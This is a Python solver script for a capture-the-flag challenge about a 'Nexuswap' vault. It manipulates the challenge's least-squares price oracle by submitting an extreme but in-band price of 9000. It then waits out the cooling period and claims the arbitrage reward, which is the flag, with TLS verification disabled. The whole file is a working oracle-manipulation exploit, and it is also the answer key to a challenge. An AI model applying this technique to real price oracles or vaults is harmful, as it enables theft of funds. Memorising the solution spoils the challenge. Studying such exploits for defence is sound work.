#!/usr/bin/env python3
"""
Solver for Misc Challenge 6: Nexuswap Vault Oracle Manipulation
Pushes an adversarial price point within the plausibility band [-1000, 10000] to the OLS oracle,
waits out the cooling period, and claims the arbitrage reward from /api/vault/claim.
"""

import argparse
import sys
import time
import requests
import urllib3

urllib3.disable_warnings()

DEFAULT_BASE_URL = "https://c579fc56-5bdb-4719-bc83-c96be942fcf6.172.31.102.101.nip.io"

def solve(base_url: str):
    s = requests.Session()
    s.verify = False

    # 1. Inspect current vault state
    print(f"[*] Checking vault status at {base_url}/api/vault/claim ...")
    init_claim = s.post(f"{base_url}/api/vault/claim", timeout=10)
    init_data = init_claim.json()
    print(f"[*] Current projection: {init_data.get('projected_price')}, Band: {init_data.get('band')}")

    if init_data.get("success"):
        flag = init_data.get("arbitrage_reward")
        print(f"[+] Vault already unlocked! Flag: {flag}")
        return flag

    # 2. Submit adversarial price point to break out of [20, 250]
    # Plausibility range: [-1000, 10000]
    target_price = 9000.0
    print(f"[*] Submitting adversarial price {target_price} to {base_url}/api/data/submit ...")
    sub_resp = s.post(f"{base_url}/api/data/submit", json={"price": target_price}, timeout=10)
    sub_resp.raise_for_status()
    sub_data = sub_resp.json()
    print(f"[+] Point accepted: {sub_data}")

    # 3. Wait out cooling period (0.5s)
    cooling_time = 0.6
    print(f"[*] Waiting {cooling_time}s cooling period...")
    time.sleep(cooling_time)

    # 4. Claim payout
    print(f"[*] Claiming payout from {base_url}/api/vault/claim ...")
    claim_resp = s.post(f"{base_url}/api/vault/claim", timeout=10)
    claim_resp.raise_for_status()
    claim_data = claim_resp.json()

    if not claim_data.get("success"):
        raise RuntimeError(f"Claim failed: {claim_data}")

    flag = claim_data.get("arbitrage_reward")
    projected = claim_data.get("projected_price")
    direction = claim_data.get("direction")

    print(f"[+] Payout claimed successfully!")
    print(f"[+] Direction: {direction}, Projected price: {projected}")
    print(f"[+] Flag: {flag}")
    return flag

def main():
    parser = argparse.ArgumentParser(description="Nexuswap Vault Oracle Solver")
    parser.add_argument("--url", default=DEFAULT_BASE_URL, help="Nexuswap instance base URL")
    args = parser.parse_args()

    flag = solve(args.url.rstrip("/"))
    print(f"\n[SUCCESS] Final Flag: {flag}")

if __name__ == "__main__":
    main()
